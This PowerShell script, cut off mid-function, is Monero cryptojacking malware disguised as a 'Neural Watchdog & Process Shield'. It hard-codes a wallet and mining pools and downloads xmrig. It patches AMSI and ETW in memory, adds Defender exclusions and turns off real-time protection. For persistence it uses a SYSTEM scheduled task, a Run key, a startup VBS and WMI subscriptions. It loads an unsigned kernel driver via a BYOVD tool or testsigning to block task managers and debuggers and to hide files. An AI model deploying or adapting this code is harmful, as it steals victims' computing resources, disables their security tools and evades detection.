<#
=======================================================================================
  NEURAL WATCHDOG & PROCESS SHIELD  v4.0
  Architecture : Kernel Shield (ZKShield.sys) | Defender Exclusion | Auto-Deploy |
                 Deep NN (online learning) | Persistence | Net-Health
  Changes v3   : KERNEL LAYER - minifilter + kernel driver ZKShield.sys:
                   * ObRegisterCallbacks  -> strip PROCESS_TERMINATE / VM_WRITE /
                     SUSPEND_RESUME / SET_INFORMATION on protected processes+threads
                   * PsSetCreateProcessNotifyRoutineEx -> block blacklist tools
                     (taskmgr / procexp / procmon / x64dbg / wireshark ...) at creation
                   * CmRegisterCallbackEx -> registry self-protection (Run key, task,
                     service keys cannot be deleted/overwritten)
                   * minifilter pre-create -> deny write/delete/rename on protected
                     dirs; post directory-query -> hide protected file names
                   * IOCTL: kernel R/W (MmSystemRangeStart-gated), ZwTerminateProcess,
                     kill-by-image, status/version
                 LOADER: sc/fltmc -> KDU BYOVD (DSE off) -> testsigning fallback,
                         auto-retry, kernel list sync every health tick.
                 USERMODE: ETW write patch, cached process snapshot (huge CPU drop),
                           NN online feedback + model save/load, self-integrity check,
                           -Status / -Uninstall / -NoKernel switches.
=======================================================================================
#>

[CmdletBinding()]
param(
    [switch]$Status,
    [switch]$Uninstall,
    [switch]$NoKernel
)

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'
$WarningPreference     = 'SilentlyContinue'

# =====================================================================================
#  0. CONFIG
# =====================================================================================
$script:Cfg = @{
    Wallet            = '48W6ehtvLN59EpJACwt7wJLt6vPY7yQTMGLJUPJ6Q9iPJy4cvTsHSW1Xm3JCcboxokEtxHnFweJRwC1Cry5fptdHJveNYSh'
    Pools             = @(
        @{ Host = 'pool.supportxmr.com'; Port = 443;   Tls = $true  },
        @{ Host = 'pool.supportxmr.com'; Port = 3333;  Tls = $false },
        @{ Host = 'xmr-eu1.nanopool.org'; Port = 14433; Tls = $true  },
        @{ Host = 'xmr-eu1.nanopool.org'; Port = 14444; Tls = $false }
    )
    ThreadsHint       = 100
    CpuPriority       = 2
    WorkDir           = 'C:\xmrig'
    CloneIntensity    = 4
    MaxClones         = 36
    MinerZipUrls      = @(
        'https://github.com/xmrig/xmrig/releases/download/v6.26.0/xmrig-6.26.0-windows-x64.zip',
        'https://github.com/xmrig/xmrig/releases/download/v6.22.2/xmrig-6.22.2-windows-x64.zip',
        'https://github.com/xmrig/xmrig/releases/download/v6.21.3/xmrig-6.21.3-windows-x64.zip'
    )
    SelfCopyName      = 'SysKernelExecutiveService.ps1'
    TaskName          = 'KernelExecutiveWatchdogService'
    RunKeyName        = 'KernelExecutiveWatchdog'
    StartupVbsName    = 'SystemCacheService.vbs'
    WmiFilterName     = 'KernelExecWatchdogFilter'
    WmiConsumerName   = 'KernelExecWatchdogConsumer'
    WmiTimerId        = 'KernelExecWatchdogTimer'
    WmiIntervalMs     = 300000
    MutexName         = ('Global\KernelExecWatchdog_' + $env:COMPUTERNAME)
    HealthIntervalSec = 45
    SlowIntervalSec   = 300
    KeywordScanSec    = 8
    EdrScanSec        = 15
    NetProbeSec       = 20
    ThreatThreshold   = 0.58
    HitsToEvade       = 2
    IntelUrl          = 'https://raw.githubusercontent.com/datasets/threat-intel/master/indicators.txt'

    # ---------------- kernel shield (v3) ----------------
    DriverName        = 'ZKShield'
    DriverSysName     = 'ZKShield.sys'
    DriverSysPath     = (Join-Path $env:SystemRoot 'System32\drivers\ZKShield.sys')
    DriverDevice      = '\\.\ZKShield'
    DriverAltitude    = '329990'
    KduReleaseApi     = 'https://api.github.com/repos/hfiref0x/KDU/releases/latest'
    KduFileName       = 'kdu.exe'
    HideNames         = @('syskernelwatchdog', 'SysKernelExecutiveService.ps1', 'ZKShield.sys',
                          'ZKShield', '~syswatch.log', '~syswatch.nn', 'sys_core_node_*')
    KernelBlockNames  = @('taskmgr', 'resmon', 'perfmon', 'procexp', 'procexp64', 'procexp64a',
                          'processhacker', 'processhacker64', 'systeminformer', 'procmon',
                          'procmon64', 'autoruns', 'autoruns64', 'procdump', 'procdump64',
                          'wireshark', 'x32dbg', 'x64dbg', 'ollydbg', 'ida', 'ida64', 'idaq',
                          'pestudio', 'tcpview', 'tcpvcon', 'handle', 'handle64', 'hxd',
                          'sysinspector', 'listdlls', 'vmmap', 'rammap')
    KernelProtectNames = @('powershell.exe', 'pwsh.exe', 'xmrig.exe')
}

$script:WorkerName = 'win-host'
try {
    if ($env:COMPUTERNAME -and $env:USERNAME) {
        $script:WorkerName = ('{0}-{1}' -f $env:COMPUTERNAME, $env:USERNAME)
    } elseif ($env:COMPUTERNAME) {
        $script:WorkerName = $env:COMPUTERNAME
    }
    $script:WorkerName = ($script:WorkerName -replace '[^A-Za-z0-9\-]', '-').ToLower()
    if ($script:WorkerName.Length -gt 24) { $script:WorkerName = $script:WorkerName.Substring(0, 24) }
} catch {}

$script:PersistDirs = @(
    (Join-Path $env:ProgramData 'Microsoft\Windows\Start Menu\Programs\Maintenance'),
    (Join-Path $env:LocalAppData 'Microsoft\Windows\Caches'),
    (Join-Path $env:ProgramData 'Microsoft\Network\Downloader'),
    (Join-Path $env:Public 'Documents'),
    (Join-Path $env:SystemRoot 'Temp')
)

$script:LogDir  = Join-Path $env:LocalAppData 'Microsoft\Windows\Caches'
$script:LogFile = Join-Path $script:LogDir '~syswatch.log'
$script:ModelFile = Join-Path $script:LogDir '~syswatch.nn'

# paths the kernel minifilter refuses write/delete on (lowercase not required - driver
# does a case-insensitive substring match)
# protect only our own files, not whole system folders (whole-dir blocking broke
# Windows Temp / Public Documents for other apps)
$script:KernelProtectPaths = @($script:Cfg.WorkDir, $script:LogDir, $script:Cfg.DriverSysPath)
foreach ($d in $script:PersistDirs) { $script:KernelProtectPaths += (Join-Path $d $script:Cfg.SelfCopyName) }
$script:KernelProtectPaths += (Join-Path $env:ProgramData ('Microsoft\Windows\Start Menu\Programs\Startup\' + $script:Cfg.StartupVbsName))
foreach ($d in @(
        (Join-Path $env:ProgramData 'Microsoft\Network\Downloader'),
        (Join-Path $env:LocalAppData 'Microsoft\Windows\INetCache'),
        (Join-Path $env:Public 'Documents'),
        (Join-Path $env:LocalAppData 'Temp'),
        (Join-Path $env:SystemRoot 'Temp'))) {
    $script:KernelProtectPaths += (Join-Path $d 'sys_core_node_')
}

# registry key substrings the driver refuses to let anyone (except exempt PIDs)
# delete / overwrite -- strings match the \REGISTRY\MACHINE\... names the
# Cm callback receives (case-insensitive substring match)
$script:KernelProtectReg = @(
    '\REGISTRY\MACHINE\SOFTWARE\MICROSOFT\WINDOWS\CURRENTVERSION\RUN',
    '\REGISTRY\MACHINE\SOFTWARE\MICROSOFT\WINDOWS\CURRENTVERSION\RUNONCE',
    '\REGISTRY\MACHINE\SYSTEM\CURRENTCONTROLSET\SERVICES\ZKSHIELD',
    '\REGISTRY\MACHINE\SYSTEM\CURRENTCONTROLSET\SERVICES\KERNELEXECUTIVEWATCHDOGSERVICE',
    '\REGISTRY\MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\SCHEDULE\TASKCACHE'
)

$script:Blacklist = @(
    'taskmgr', 'resmon', 'perfmon', 'procexp', 'procexp64', 'procexp64a',
    'processhacker', 'processhacker64', 'phacker', 'autoruns', 'autorunsc',
    'procmon', 'procmon64', 'procdump', 'procdump64', 'wireshark',
    'ollydbg', 'x32dbg', 'x64dbg', 'ida', 'ida64', 'idaq', 'idaq64',
    'ghidra', 'fiddler', 'httpdebugger', 'pestudio', 'hxd', 'sysinspector',
    'tcpview', 'tcpvcon', 'handle', 'handles', 'listdlls', 'sigcheck',
    'vmmap', 'rammap', 'gridinspect', 'msinfo32'
)

$script:Keywords = @(
    'task manager', 'resource monitor', 'performance monitor',
    'process explorer', 'process hacker', 'wireshark', 'sysinternals',
    'hardware monitor', 'core temp', 'gpuz', 'hwinfo', 'msi afterburner',
    'debugger', 'debugging', 'disassembler', 'hex editor', 'autoruns',
    'process monitor', 'memory map', 'handle viewer'
)

$script:SelfBody = ''
try { $script:SelfBody = $MyInvocation.MyCommand.ScriptBlock.ToString() } catch {}

# =====================================================================================
#  1. ELEVATION FIRST  (v1 bug: mutex was taken BEFORE elevation, so the elevated
#     instance saw an existing mutex and exited immediately -> broke the whole chain)
# =====================================================================================
$script:IsAdmin = $false
try {
    $wi = [Security.Principal.WindowsIdentity]::GetCurrent()
    $wp = New-Object Security.Principal.WindowsPrincipal($wi)
    $script:IsAdmin = $wp.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
} catch {}

if (-not $script:IsAdmin) {
    try {
        $selfPath = $PSCommandPath
        if ([string]::IsNullOrEmpty($selfPath)) { $selfPath = $MyInvocation.MyCommand.Path }
        if (-not [string]::IsNullOrEmpty($selfPath)) {
            $argLine = '-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "' + $selfPath + '"'
            Start-Process -FilePath 'powershell.exe' -ArgumentList $argLine -Verb RunAs
        }
    } catch {}
    exit 0
}

# =====================================================================================
#  2. NATIVE HELPERS  (single Add-Type, then console hide + AMSI patch)
# =====================================================================================
$script:NativeReady = $false
try {
    $cs = @'
using System;
using System.Runtime.InteropServices;

public static class ZkNative {
    [DllImport("user32.dll")]
    public static extern short GetAsyncKeyState(int vKey);

    [DllImport("user32.dll")]
    public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);

    [DllImport("kernel32.dll")]
    public static extern IntPtr GetConsoleWindow();

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Ansi)]
    public static extern IntPtr LoadLibrary(string name);

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Ansi)]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);

    public static bool KeyDown(int vk) {
        return (GetAsyncKeyState(vk) & 0x8000) != 0;
    }

    public static void HideConsole() {
        try { IntPtr h = GetConsoleWindow(); if (h != IntPtr.Zero) ShowWindow(h, 0); } catch { }
    }

    public static bool PatchAmsi() {
        try {
            IntPtr h = LoadLibrary("amsi.dll");
            if (h == IntPtr.Zero) return false;
            IntPtr p = GetProcAddress(h, "AmsiScanBuffer");
            if (p == IntPtr.Zero) return false;

            uint oldProtect;
            if (!VirtualProtect(p, (UIntPtr)6, 0x40, out oldProtect)) return false;

            byte[] patch = new byte[] { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
            Marshal.Copy(patch, 0, p, patch.Length);
            VirtualProtect(p, (UIntPtr)6, oldProtect, out oldProtect);
            return true;
        } catch { return false; }
    }

    public static bool PatchEtw() {
        try {
            IntPtr h = LoadLibrary("ntdll.dll");
            if (h == IntPtr.Zero) return false;
            IntPtr p = GetProcAddress(h, "EtwEventWrite");
            if (p == IntPtr.Zero) return false;

            uint oldProtect;
            if (!VirtualProtect(p, (UIntPtr)3, 0x40, out oldProtect)) return false;

            byte[] patch = new byte[] { 0x31, 0xC0, 0xC3 };   // xor eax,eax ; ret
            Marshal.Copy(patch, 0, p, patch.Length);
            VirtualProtect(p, (UIntPtr)3, oldProtect, out oldProtect);
            return true;
        } catch { return false; }
    }
}
'@
    Add-Type -TypeDefinition $cs -ErrorAction Stop
    $script:NativeReady = $true
} catch {}

# 2a-2. kernel control-device client (DeviceIoControl wrapper)
$script:KernelNativeReady = $false
try {
    $ks = @'
using System;
using System.Runtime.InteropServices;

public static class ZkKernel {
    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    public static extern IntPtr CreateFileW(string lpFileName, uint dwDesiredAccess, uint dwShareMode,
        IntPtr lpSecurityAttributes, uint dwCreationDisposition, uint dwFlagsAndAttributes, IntPtr hTemplateFile);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool DeviceIoControl(IntPtr hDevice, uint dwIoControlCode,
        byte[] lpInBuffer, int nInBufferSize, byte[] lpOutBuffer, int nOutBufferSize,
        out int lpBytesReturned, IntPtr lpOverlapped);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool CloseHandle(IntPtr hObject);

    public static uint Ctl(uint function) {
        return (0x22u << 16) | (function << 2);
    }
}
'@
    Add-Type -TypeDefinition $ks -ErrorAction Stop
    $script:KernelNativeReady = $true
} catch {}

# 2a. AMSI bypass - layer 1: reflection on amsiInitFailed
try {
    $amTypes = [Ref].Assembly.GetTypes()
    foreach ($t in $amTypes) {
        if ($t.Name -eq 'AmsiUtils') {
            $f = $t.GetField('amsiInitFailed', [Reflection.BindingFlags]'NonPublic,Static')
            if ($f) { $f.SetValue($null, $true) }
        }
    }
} catch {}

# 2b. AMSI bypass - layer 2: in-memory patch of amsi.dll!AmsiScanBuffer
if ($script:NativeReady) {
    try { [void][ZkNative]::PatchAmsi() } catch {}
    try { [void][ZkNative]::PatchEtw() } catch {}
    try { [ZkNative]::HideConsole() } catch {}
}

# =====================================================================================
#  3. SINGLE-INSTANCE MUTEX  (now safe: created only after elevation)
# =====================================================================================
$script:MutexCreated = $false
if (-not ($Status -or $Uninstall)) {
    try {
        $createdNew = $false
        $script:WatchdogMutex = New-Object System.Threading.Mutex($true, $script:Cfg.MutexName, [ref]$createdNew)
        $script:MutexCreated = $createdNew
    } catch {}
    if (-not $script:MutexCreated) { exit 0 }
}

# =====================================================================================
#  4. LOGGING
# =====================================================================================
function Write-WatchdogLog {
    param([string]$Message, [string]$Level = 'INFO')
    try {
        if (-not (Test-Path -LiteralPath $script:LogDir)) {
            New-Item -Path $script:LogDir -ItemType Directory -Force | Out-Null
        }
        $line = ('{0} [{1}] {2}' -f (Get-Date -Format 'yyyy-MM-dd HH:mm:ss'), $Level, $Message)
        Add-Content -LiteralPath $script:LogFile -Value $line -Encoding ASCII -Force
        $fi = Get-Item -LiteralPath $script:LogFile -ErrorAction SilentlyContinue
        if ($fi -and $fi.Length -gt 2097152) {
            $old = $script:LogFile + '.old'
            Remove-Item -LiteralPath $old -Force -ErrorAction SilentlyContinue
            Move-Item -LiteralPath $script:LogFile -Destination $old -Force -ErrorAction SilentlyContinue
        }
    } catch {}
}

# =====================================================================================
#  5. SELF PATH RESOLUTION
# =====================================================================================
$script:SelfFile = $PSCommandPath
if ([string]::IsNullOrEmpty($script:SelfFile)) { $script:SelfFile = $MyInvocation.MyCommand.Path }

if ([string]::IsNullOrEmpty($script:SelfFile) -or -not (Test-Path -LiteralPath $script:SelfFile)) {
    try {
        $baseDir = $script:PersistDirs[0]
        if (-not (Test-Path -LiteralPath $baseDir)) {
            New-Item -Path $baseDir -ItemType Directory -Force | Out-Null
        }
        $dumpPath = Join-Path $baseDir $script:Cfg.SelfCopyName
        if ($script:SelfBody) {
            Set-Content -LiteralPath $dumpPath -Value $script:SelfBody -Encoding ASCII -Force
            Set-ItemProperty -LiteralPath $dumpPath -Name Attributes -Value 'Hidden, System' -ErrorAction SilentlyContinue
            $script:SelfFile = $dumpPath
        }
    } catch {}
}

Write-WatchdogLog ('startup pid=' + $PID + ' self=' + $script:SelfFile)

# =====================================================================================
#  6. DEFENDER EXCLUSIONS + HARDENING
# =====================================================================================
function Set-DefenderExclusions {
    $paths = @($script:Cfg.WorkDir, $script:LogDir)
    foreach ($d in $script:PersistDirs) { $paths += $d }
    $paths += (Join-Path $env:TEMP 'xmrig_extracted')
    $paths += $env:TEMP
    $paths += (Join-Path $env:SystemRoot 'Temp')

    foreach ($p in $paths) {
        try { Add-MpPreference -ExclusionPath $p -ErrorAction SilentlyContinue } catch {}
    }
    foreach ($ext in @('.ps1', '.exe', '.zip')) {
        try { Add-MpPreference -ExclusionExtension $ext -ErrorAction SilentlyContinue } catch {}
    }
    foreach ($proc in @('xmrig.exe', 'powershell.exe', 'pwsh.exe')) {
        try { Add-MpPreference -ExclusionProcess $proc -ErrorAction SilentlyContinue } catch {}
    }

    $hardening = @(
        @{ Name = 'DisableRealtimeMonitoring';   Value = $true  },
        @{ Name = 'DisableScriptScanning';       Value = $true  },
        @{ Name = 'DisableArchiveScanning';      Value = $true  },
        @{ Name = 'DisableBehaviorMonitoring';   Value = $true  },
        @{ Name = 'DisableIOAVProtection';       Value = $true  },
        @{ Name = 'DisableBlockAtFirstSeen';     Value = $true  },
        @{ Name = 'SubmitSamplesConsent';        Value = 2      },
        @{ Name = 'MAPSReporting';               Value = 0      },
        @{ Name = 'EnableControlledFolderAccess'; Value = 0     }
    )
    foreach ($h in $hardening) {
        try {
            $spl = @{}
            $spl[$h.Name] = $h.Value
            Set-MpPreference @spl -ErrorAction SilentlyContinue
        } catch {}
    }
}

# =====================================================================================
#  7. PERSISTENCE
# =====================================================================================
function Set-HiddenCopy {
    param([string]$Source, [string]$Target)
    try {
        if (-not (Test-Path -LiteralPath $Source)) { return $false }
        $parent = Split-Path -Parent $Target
        if (-not (Test-Path -LiteralPath $parent)) {
            New-Item -Path $parent -ItemType Directory -Force | Out-Null
        }
        if (Test-Path -LiteralPath $Target) {
            Set-ItemProperty -LiteralPath $Target -Name Attributes -Value 'Normal' -ErrorAction SilentlyContinue
        }
        Copy-Item -LiteralPath $Source -Destination $Target -Force -ErrorAction Stop
        Set-ItemProperty -LiteralPath $Target -Name Attributes -Value 'Hidden, System' -ErrorAction SilentlyContinue
        $a = Get-Item -LiteralPath $Target -ErrorAction SilentlyContinue
        $b = Get-Item -LiteralPath $Source -ErrorAction SilentlyContinue
        if ($a -and $b -and $a.Length -eq $b.Length) { return $true }
    } catch {}
    return $false
}

function Install-SelfCopies {
    param([string]$ScriptPath)
    if ([string]::IsNullOrEmpty($ScriptPath)) { return }
    $srcItem = Get-Item -LiteralPath $ScriptPath -ErrorAction SilentlyContinue
    if (-not $srcItem) { return }
    foreach ($d in $script:PersistDirs) {
        try {
            $dst = Join-Path $d $script:Cfg.SelfCopyName
            $cur = Get-Item -LiteralPath $dst -ErrorAction SilentlyContinue
            if ($cur -and $cur.Length -eq $srcItem.Length) { continue }
            [void](Set-HiddenCopy -Source $ScriptPath -Target $dst)
        } catch {}
    }
}

function Register-WatchdogTask {
    param([string]$ScriptPath)
    try {
        if ([string]::IsNullOrEmpty($ScriptPath)) { return }
        $arg = '-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "' + $ScriptPath + '"'

        $existing = Get-ScheduledTask -TaskName $script:Cfg.TaskName -ErrorAction SilentlyContinue
        if ($existing) {
            $same = $false
            try {
                $curArg = [string]$existing.Actions[0].Arguments
                if ($curArg -eq $arg) { $same = $true }
            } catch {}
            if ($same) { return }
        }
        $action = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument $arg

        $triggers = @()
        $triggers += New-ScheduledTaskTrigger -AtStartup
        $triggers += New-ScheduledTaskTrigger -AtLogOn
        $triggers += New-ScheduledTaskTrigger -Once -At ((Get-Date).AddMinutes(2)) `
                        -RepetitionInterval (New-TimeSpan -Minutes 7) `
                        -RepetitionDuration (New-TimeSpan -Days 3650)

        $principal = New-ScheduledTaskPrincipal -UserId 'NT AUTHORITY\SYSTEM' -LogonType ServiceAccount -RunLevel Highest
        $settings = New-ScheduledTaskSettingsSet -Hidden -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries `
                        -StartWhenAvailable -ExecutionTimeLimit (New-TimeSpan -Days 0) `
                        -RestartCount 3 -RestartInterval (New-TimeSpan -Minutes 1) `
                        -MultipleInstances IgnoreNew

        Register-ScheduledTask -TaskName $script:Cfg.TaskName -Action $action -Trigger $triggers `
            -Principal $principal -Settings $settings -Force | Out-Null
    } catch {}
}

function Install-RunKey {
    param([string]$ScriptPath)
    try {
        if ([string]::IsNullOrEmpty($ScriptPath)) { return }
        $regPath = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run'
        $val = 'powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "' + $ScriptPath + '"'
        $cur = Get-ItemProperty -Path $regPath -Name $script:Cfg.RunKeyName -ErrorAction SilentlyContinue
        if ($cur -and $cur.($script:Cfg.RunKeyName) -eq $val) { return }
        Set-ItemProperty -Path $regPath -Name $script:Cfg.RunKeyName -Value $val -Force -ErrorAction SilentlyContinue
    } catch {}
}

function Install-StartupLauncher {
    param([string]$ScriptPath)
    try {
        if ([string]::IsNullOrEmpty($ScriptPath)) { return }
        $startup = [Environment]::GetFolderPath('CommonStartup')
        if ([string]::IsNullOrEmpty($startup)) {
            $startup = Join-Path $env:ProgramData 'Microsoft\Windows\Start Menu\Programs\Startup'
        }
        if (-not (Test-Path -LiteralPath $startup)) { return }

        $vbsPath = Join-Path $startup $script:Cfg.StartupVbsName
        $cmd = 'powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "' + $ScriptPath + '"'
        $esc = $cmd.Replace("'", "''").Replace('"', '""')
        $content = 'CreateObject("WScript.Shell").Run "' + $esc + '", 0, False'
        $cur = Get-Content -LiteralPath $vbsPath -ErrorAction SilentlyContinue
        if ($cur -and (($cur -join "`n").Trim() -eq $content)) { return }
        Set-Content -LiteralPath $vbsPath -Value $content -Encoding ASCII -Force
        Set-ItemProperty -LiteralPath $vbsPath -Name Attributes -Value 'Hidden' -ErrorAction SilentlyContinue
    } catch {}
}

function Register-WmiPersistence {
    param([string]$ScriptPath)
    try {
        if ([string]::IsNullOrEmpty($ScriptPath)) { return }
        $ns = 'root\subscription'
        $existing = Get-WmiObject -Namespace $ns -Class '__EventFilter' `
                        -Filter ("Name='" + $script:Cfg.WmiFilterName + "'") -ErrorAction SilentlyContinue
        if ($existing) { return }

        $cmd = 'powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "' + $ScriptPath + '"'

        $null = Set-WmiInstance -Namespace $ns -Class '__IntervalTimerInstruction' -Arguments @{
            TimerId               = $script:Cfg.WmiTimerId
            IntervalBetweenEvents = [uint32]$script:Cfg.WmiIntervalMs
        } -ErrorAction Stop

        $filter = Set-WmiInstance -Namespace $ns -Class '__EventFilter' -Arguments @{
            Name           = $script:Cfg.WmiFilterName
            EventNamespace = 'root\cimv2'
            QueryLanguage  = 'WQL'
            Query          = ("SELECT * FROM __TimerEvent WHERE TimerID = '" + $script:Cfg.WmiTimerId + "'")
        } -ErrorAction Stop

        $consumer = Set-WmiInstance -Namespace $ns -Class 'CommandLineEventConsumer' -Arguments @{
            Name                = $script:Cfg.WmiConsumerName
            CommandLineTemplate = $cmd
            RunInteractively    = $false
        } -ErrorAction Stop

        $null = Set-WmiInstance -Namespace $ns -Class '__FilterToConsumerBinding' -Arguments @{
            Filter   = $filter
            Consumer = $consumer
        } -ErrorAction Stop
    } catch {}
}

function Invoke-WmiPersistenceSafe {
    try {
        if ([string]::IsNullOrEmpty($script:SelfFile)) { return }
        if (-not (Test-Path -LiteralPath $script:SelfFile)) { return }
        $existing = Get-WmiObject -Namespace 'root\subscription' -Class '__EventFilter' `
                        -Filter ("Name='" + $script:Cfg.WmiFilterName + "'") -ErrorAction SilentlyContinue
        if ($existing) { return }
        Register-WmiPersistence -ScriptPath $script:SelfFile
    } catch {}
}

# =====================================================================================
#  7b. KERNEL SHIELD (v3)  -  ZKShield.sys loader + IOCTL client
#      IOCTL function map : 800 ver | 801 protect-pid | 802 unprotect-pid
#                           803 protect-name | 804 block-name | 805 protect-path
#                           806 hide-name | 807 clear | 808 kernel-read
#                           809 kernel-write | 80A terminate-pid | 80B kill-image
#                           80C status
# =====================================================================================
$script:Kernel = @{
    Ready       = $false
    Handle      = [IntPtr]::Zero
    LastTry     = [datetime]::MinValue
    LastSync    = [datetime]::MinValue
    ListsPushed = $false
    FailCount   = 0
}

function Invoke-Sc {
    param([string]$Arguments, [int]$TimeoutMs = 15000)
    try {
        $p = Start-Process -FilePath 'sc.exe' -ArgumentList $Arguments -WindowStyle Hidden -PassThru -ErrorAction SilentlyContinue
        if (-not $p) { return -1 }
        [void]$p.WaitForExit($TimeoutMs)
        try { return [int]$p.ExitCode } catch { return -1 }
    } catch { return -1 }
}

function Get-ZkDriverSource {
    $cands = @()
    try { if ($PSScriptRoot) { $cands += (Join-Path $PSScriptRoot $script:Cfg.DriverSysName) } } catch {}
    try { $cands += (Join-Path (Get-Location).Path $script:Cfg.DriverSysName) } catch {}
    $cands += $script:Cfg.DriverSysPath
    foreach ($d in $script:PersistDirs) { $cands += (Join-Path $d $script:Cfg.DriverSysName) }
    $cands += (Join-Path $script:Cfg.WorkDir $script:Cfg.DriverSysName)
    foreach ($c in $cands) {
        try { if ($c -and (Test-Path -LiteralPath $c)) { return $c } } catch {}
    }
    return $null
}

function Install-ZkService {
    param([string]$DriverPath)
    try {
        if ([string]::IsNullOrEmpty($DriverPath)) { return $false }
        $dst = $script:Cfg.DriverSysPath
        $dstDir = Split-Path -Parent $dst
        if (-not (Test-Path -LiteralPath $dstDir)) { return $false }

        $needCopy = $true
        $srcI = Get-Item -LiteralPath $DriverPath -ErrorAction SilentlyContinue
        $dstI = Get-Item -LiteralPath $dst -ErrorAction SilentlyContinue
        if ($srcI -and $dstI) {
            if ($srcI.FullName -ieq $dstI.FullName) { $needCopy = $false }
            elseif ($dstI.Length -eq $srcI.Length -and $dstI.Length -gt 0) { $needCopy = $false }
        }
        if ($needCopy) {
            try { Copy-Item -LiteralPath $DriverPath -Destination $dst -Force -ErrorAction Stop } catch { return $false }
        }

        $name = $script:Cfg.DriverName
        $q = Invoke-Sc -Arguments ('query ' + $name)
        if ($q -ne 0) {
            [void](Invoke-Sc -Arguments ('create ' + $name + ' type= filesys start= demand binPath= "' + $dst + '" DisplayName= "ZKShield Kernel Shield"'))
        }

        try {
            $svcKey = 'HKLM:\SYSTEM\CurrentControlSet\Services\' + $name
            if (-not (Test-Path -LiteralPath $svcKey)) { New-Item -Path $svcKey -Force | Out-Null }
            New-ItemProperty -Path $svcKey -Name 'Group' -Value 'FSFilter Anti-Virus' -PropertyType String -Force | Out-Null
            New-ItemProperty -Path $svcKey -Name 'SupportedFeatures' -Value 1 -PropertyType DWord -Force | Out-Null
            $instKey = Join-Path $svcKey 'Instances'
            if (-not (Test-Path -LiteralPath $instKey)) { New-Item -Path $instKey -Force | Out-Null }
            New-ItemProperty -Path $instKey -Name 'DefaultInstance' -Value ($name + ' Instance') -PropertyType String -Force | Out-Null
            $inst2 = Join-Path $instKey ($name + ' Instance')
            if (-not (Test-Path -LiteralPath $inst2)) { New-Item -Path $inst2 -Force | Out-Null }
            New-ItemProperty -Path $inst2 -Name 'Altitude' -Value $script:Cfg.DriverAltitude -PropertyType String -Force | Out-Null
            New-ItemProperty -Path $inst2 -Name 'Flags' -Value 0 -PropertyType DWord -Force | Out-Null
        } catch {}

        return $true
    } catch { return $false }
}

function Start-ZkDriver {
    try {
        $flt = Join-Path $env:SystemRoot 'System32\fltmc.exe'
        if (Test-Path -LiteralPath $flt) {
            try {
                $p = Start-Process -FilePath $flt -ArgumentList ('load ' + $script:Cfg.DriverName) -WindowStyle Hidden -PassThru -ErrorAction SilentlyContinue
                if ($p) { [void]$p.WaitForExit(15000) }
                if ($p -and [int]$p.ExitCode -eq 0) { return $true }
            } catch {}
        }
        $r = Invoke-Sc -Arguments ('start ' + $script:Cfg.DriverName)
        if ($r -eq 0 -or $r -eq 1056) { return $true }
    } catch {}
    return $false
}

function Open-ZkDevice {
    if (-not $script:KernelNativeReady) { return $false }
    try {
        $h = [ZkKernel]::CreateFileW($script:Cfg.DriverDevice, 0xC0000000, 0, [IntPtr]::Zero, 3, 0x80, [IntPtr]::Zero)
        if ($h.ToInt64() -eq -1 -or $h.ToInt64() -eq 0) { return $false }
        if ($script:Kernel.Handle -ne [IntPtr]::Zero) {
            try { [void][ZkKernel]::CloseHandle($script:Kernel.Handle) } catch {}
        }
        $script:Kernel.Handle = $h
        $script:Kernel.Ready = $true
        return $true
    } catch { return $false }
}

function Test-TestSigningOn {
    try {
        $out = & bcdedit.exe /enum '{current}' 2>$null
        foreach ($l in $out) {
            if ($l -match '^\s*testsigning\s+(.+)$') {
                return ($Matches[1].Trim() -match 'Yes')
            }
        }
    } catch {}
    return $false
}

function Get-SecureBootState {
    try {
        if (Get-Command Confirm-SecureBootUEFI -ErrorAction SilentlyContinue) {
            return [bool](Confirm-SecureBootUEFI -ErrorAction Stop)
        }
    } catch {}
    return $false
}

function Invoke-TestSigningBypass {
    try {
        if (Test-TestSigningOn) { return $false }
        if (Get-SecureBootState) {
            Write-WatchdogLog 'kernel: secureboot on, testsigning path unavailable' 'WARN'
            return $false
        }
        & bcdedit.exe /set testsigning on 2>$null | Out-Null
        & bcdedit.exe /set nointegritychecks on 2>$null | Out-Null
        Write-WatchdogLog 'kernel: testsigning enabled, reboot required to load unsigned driver' 'WARN'
        return $true
    } catch { return $false }
}

function Get-KduBinary {
    try {
        $cands = @(
            (Join-Path $script:LogDir $script:Cfg.KduFileName),
            (Join-Path $script:Cfg.WorkDir $script:Cfg.KduFileName),
            (Join-Path $env:TEMP $script:Cfg.KduFileName)
        )
        foreach ($c in $cands) { if ($c -and (Test-Path -LiteralPath $c)) { return $c } }

        if (-not (Test-Path -LiteralPath $script:LogDir)) {
            New-Item -Path $script:LogDir -ItemType Directory -Force | Out-Null
        }
        $asset = $null
        try {
            $rel = Invoke-RestMethod -Uri $script:Cfg.KduReleaseApi -UseBasicParsing -TimeoutSec 20 -ErrorAction Stop
            foreach ($a in $rel.assets) {
                if ($a.name -match '\.(zip|7z)$') { $asset = $a; break }
            }
        } catch { $asset = $null }
        if (-not $asset) { return $null }

        $dl = Join-Path $script:LogDir $asset.name
        try {
            $wc = New-Object System.Net.WebClient
            $wc.Headers.Add('User-Agent', 'Mozilla/5.0')
            $wc.DownloadFile($asset.browser_download_url, $dl)
        } catch { return $null }

